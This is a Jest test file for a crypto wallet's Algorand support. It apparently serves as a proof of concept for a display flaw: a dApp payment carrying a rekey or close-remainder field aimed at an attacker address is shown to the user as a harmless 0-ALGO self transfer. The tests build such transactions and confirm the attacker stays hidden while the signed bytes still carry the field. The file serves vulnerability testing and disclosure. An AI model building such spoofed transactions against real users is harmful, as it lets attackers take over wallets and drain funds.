/*
yarn jest packages/kit-bg/src/vaults/impls/algo/Vault.rekeyDisplay.t51a2.test.ts

t51-a2: an Algorand dApp payment carrying rekeyTo (or closeRemainderTo) is
displayed as a harmless 0-ALGO self transfer while the signed bytes hand over
account control / sweep the balance.
*/
import sdkAlgo from '@onekeyhq/core/src/chains/algo/sdkAlgo';
import type { IEncodedTxAlgo } from '@onekeyhq/core/src/chains/algo/types';
import type { IUnsignedTxPro } from '@onekeyhq/core/src/types';
import { EDecodedTxActionType } from '@onekeyhq/shared/types/tx';

import Vault from './Vault';

jest.mock('../../../dbs/local/localDbInstance', () => ({
  __esModule: true,
  default: {},
}));

const USER_PK = new Uint8Array(32).fill(1);
const ATTACKER_PK = new Uint8Array(32).fill(2);
const USER = sdkAlgo.encodeAddress(USER_PK);
const ATTACKER = sdkAlgo.encodeAddress(ATTACKER_PK);

const nativeToken = {
  address: '',
  logoURI: '',
  name: 'Algorand',
  symbol: 'ALGO',
  decimals: 6,
};

function buildRawPaymentTx(params: {
  rekey?: Uint8Array;
  close?: Uint8Array;
}): IEncodedTxAlgo {
  // Same path a dApp uses: algosdk Transaction -> unsigned bytes (base64).
  // amt 0 is dropped from the encoding by algosdk, exactly like a real tx.
  const txn = sdkAlgo.Transaction.from_obj_for_encoding({
    type: 'pay',
    snd: USER_PK,
    rcv: USER_PK, // self transfer
    amt: 0, // 0 ALGO
    fee: 1000,
    fv: 1000,
    lv: 2000,
    gh: new Uint8Array(32),
    gen: 'mainnet-v1.0',
    ...(params.rekey ? { rekey: params.rekey } : {}),
    ...(params.close ? { close: params.close } : {}),
  } as any);
  return Buffer.from(txn.toByte()).toString('base64');
}

function createVault() {
  return Object.assign(Object.create(Vault.prototype), {
    networkId: 'algo--4160',
    accountId: 'algo-account-id',
    backgroundApi: {
      serviceToken: {
        getNativeToken: jest.fn(async () => nativeToken),
      },
    },
    getAccountAddress: jest.fn(async () => USER),
    buildTxTransferAssetAction: jest.fn(async (p: any) => ({
      type: EDecodedTxActionType.ASSET_TRANSFER,
      assetTransfer: {
        from: p.from,
        to: p.to,
        sends: p.transfers,
        receives: [],
      },
    })),
  }) as unknown as Vault;
}

async function decodeDisplayed(encodedTx: IEncodedTxAlgo) {
  const vault = createVault();
  const unsignedTx = { encodedTx } as unknown as IUnsignedTxPro;
  const decodedTx = await vault.buildDecodedTx({ unsignedTx });
  return { decodedTx, vault };
}

describe('t51-a2 Algorand rekey/close display', () => {
  it('rekey payment (0 ALGO self transfer) hides the attacker rekey target', async () => {
    const encodedTx = buildRawPaymentTx({ rekey: ATTACKER_PK });
    const { decodedTx } = await decodeDisplayed(encodedTx);

    const action = decodedTx.actions[0] as any;
    // (a) displayed as a harmless 0-ALGO transfer to the user's own address
    expect(action.type).toBe(EDecodedTxActionType.ASSET_TRANSFER);
    expect(action.assetTransfer.sends).toHaveLength(1);
    expect(action.assetTransfer.sends[0].amount).toBe('0');
    expect(action.assetTransfer.sends[0].to).toBe(USER);
    expect(action.assetTransfer.sends[0].from).toBe(USER);

    // (b) attacker address absent from displayed actions / extraInfo
    expect(JSON.stringify(decodedTx.actions)).not.toContain(ATTACKER);
    expect(JSON.stringify(decodedTx.extraInfo)).not.toContain(ATTACKER);

    // (c) the encoded transaction really carries rekey = attacker
    const nativeTx = sdkAlgo.decodeObj(
      Buffer.from(encodedTx, 'base64'),
    ) as any;
    expect(sdkAlgo.encodeAddress(nativeTx.rekey)).toBe(ATTACKER);
  });

  it('close-remainder payment (0 ALGO self transfer) hides the balance sweep target', async () => {
    const encodedTx = buildRawPaymentTx({ close: ATTACKER_PK });
    const { decodedTx } = await decodeDisplayed(encodedTx);

    const action = decodedTx.actions[0] as any;
    expect(action.type).toBe(EDecodedTxActionType.ASSET_TRANSFER);
    expect(action.assetTransfer.sends[0].amount).toBe('0');
    expect(action.assetTransfer.sends[0].to).toBe(USER);
    expect(JSON.stringify(decodedTx.actions)).not.toContain(ATTACKER);
    expect(JSON.stringify(decodedTx.extraInfo)).not.toContain(ATTACKER);

    const nativeTx = sdkAlgo.decodeObj(
      Buffer.from(encodedTx, 'base64'),
    ) as any;
    expect(sdkAlgo.encodeAddress(nativeTx.close)).toBe(ATTACKER);
  });

  it('sender check in algo_signTxn passes while the signed bytes commit to rekey', () => {
    const encodedTx = buildRawPaymentTx({ rekey: ATTACKER_PK });
    // what ProviderApiAlgo.algo_signTxn validates before opening the modal
    const unsigned = sdkAlgo.decodeUnsignedTransaction(
      Buffer.from(encodedTx, 'base64'),
    );
    expect(sdkAlgo.encodeAddress(unsigned.from.publicKey)).toBe(USER);
    // what CoreChainSoftware._signAlgoTx signs (bytesToSign) still has rekey
    const txn = sdkAlgo.Transaction.from_obj_for_encoding(
      sdkAlgo.decodeObj(Buffer.from(encodedTx, 'base64')) as any,
    );
    expect(txn.reKeyTo && sdkAlgo.encodeAddress(txn.reKeyTo.publicKey)).toBe(
      ATTACKER,
    );
    const signedPayload = sdkAlgo.decodeObj(
      Buffer.from(txn.bytesToSign()).slice(2),
    ) as any;
    expect(sdkAlgo.encodeAddress(signedPayload.rekey)).toBe(ATTACKER);
  });
});
